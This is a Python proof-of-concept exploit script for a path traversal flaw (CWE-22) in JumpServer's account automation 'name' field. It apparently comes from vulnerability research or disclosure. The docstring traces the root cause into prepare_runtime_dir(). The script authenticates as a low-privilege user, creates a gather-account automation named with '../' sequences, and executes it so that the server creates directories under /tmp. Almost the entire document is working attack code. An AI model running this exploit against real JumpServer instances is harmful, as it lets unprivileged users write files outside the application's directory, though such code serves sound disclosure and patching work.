#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
JumpServer — Asset/Account automation task `name` path traversal: a low-privilege user
with an automation add-permission makes the runner create directories and write
inventory/credential files outside ANSIBLE_DIR.

CWE-22 (Path Traversal).

Dynamically verified on official jumpserver/jms_all:v4.10.16 via the non-license-gated
gather-account-automations endpoint: a non-superuser POSTed name="../../../../../../tmp/..."
(HTTP 201, name stored verbatim); running the automation created that directory under /tmp,
outside ANSIBLE_DIR.

ROOT CAUSE
BaseAutomation.name is not path-sanitized (validate_name only checks uniqueness). It flows
into execution.snapshot["name"] -> prepare_runtime_dir():
  dir_name = "{}_{}".format(task_name.replace(" ","_"), execution.id)
  path = os.path.join(ANSIBLE_DIR, "automations", type, dir_name, ts)
  os.makedirs(path, ...)                          (apps/assets/automations/base/manager.py)
so "../" escapes ANSIBLE_DIR.

NOTE ON ENDPOINT CHOICE
The change-secret-automations endpoint is XPACK/license-gated (IsValidLicense). The
gather-account-automations endpoint hits the SAME sink and is NOT license-gated, so it is
used here to demonstrate the flaw on a standard (unlicensed) install.

AUTH: AccessKey (HTTP Signature) of a user holding e.g. accounts.add_gatheraccountsautomation.

DEPENDENCY:  pip install requests drf-httpsig

USAGE:
    python3 poc_09_automation_name_path_traversal.py http://<target> \
        --key <key> --secret <secret> --asset <asset_uuid>
"""
import argparse
import datetime
import time

import requests
from httpsig.requests_auth import HTTPSignatureAuth

requests.packages.urllib3.disable_warnings()


def auth(key, secret):
    return HTTPSignatureAuth(key_id=key, secret=secret, algorithm="hmac-sha256",
                             headers=["(request-target)", "accept", "date"])


def headers(org):
    return {"Accept": "application/json", "X-JMS-ORG": org, "Content-Type": "application/json",
            "Date": datetime.datetime.utcnow().strftime("%a, %d %b %Y %H:%M:%S GMT")}


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("base_url")
    ap.add_argument("--key", required=True)
    ap.add_argument("--secret", required=True)
    ap.add_argument("--asset", required=True, help="an asset UUID the user can reference")
    ap.add_argument("--org", default="00000000-0000-0000-0000-000000000002")
    args = ap.parse_args()
    B = args.base_url.rstrip("/"); s = requests.Session(); s.verify = False

    prof = s.get(B + "/api/v1/users/profile/", auth=auth(args.key, args.secret),
                 headers=headers(args.org), timeout=15).json()
    print("[*] acting as %r  is_superuser=%s" % (prof.get("username"), prof.get("is_superuser")))

    mark = "jms_v005_%d" % int(time.time())
    name = "../../../../../../tmp/" + mark
    body = {"name": name, "is_periodic": False, "is_sync_account": False,
            "check_risk": False, "assets": [args.asset]}
    import json as _j
    r = s.post(B + "/api/v1/accounts/gather-account-automations/", data=_j.dumps(body),
               auth=auth(args.key, args.secret), headers=headers(args.org), timeout=20)
    print("[*] POST gather-account-automations name=%r -> %s" % (name, r.status_code))
    if r.status_code not in (200, 201):
        print("[-] rejected: %s" % r.text[:250]); return
    autid = r.json().get("id")
    print("[*] created automation id=%s (name stored verbatim)" % autid)

    # execute it to trigger prepare_runtime_dir()
    ex = s.post(B + "/api/v1/accounts/gather-account-executions/",
                data=_j.dumps({"automation": autid}),
                auth=auth(args.key, args.secret), headers=headers(args.org), timeout=20)
    print("[*] POST gather-account-executions -> %s" % ex.status_code)
    print("[+] On the JumpServer host/container, verify the escaped directory:")
    print("      ls -d /tmp/%s_*      # created OUTSIDE ANSIBLE_DIR" % mark)


if __name__ == "__main__":
    main()
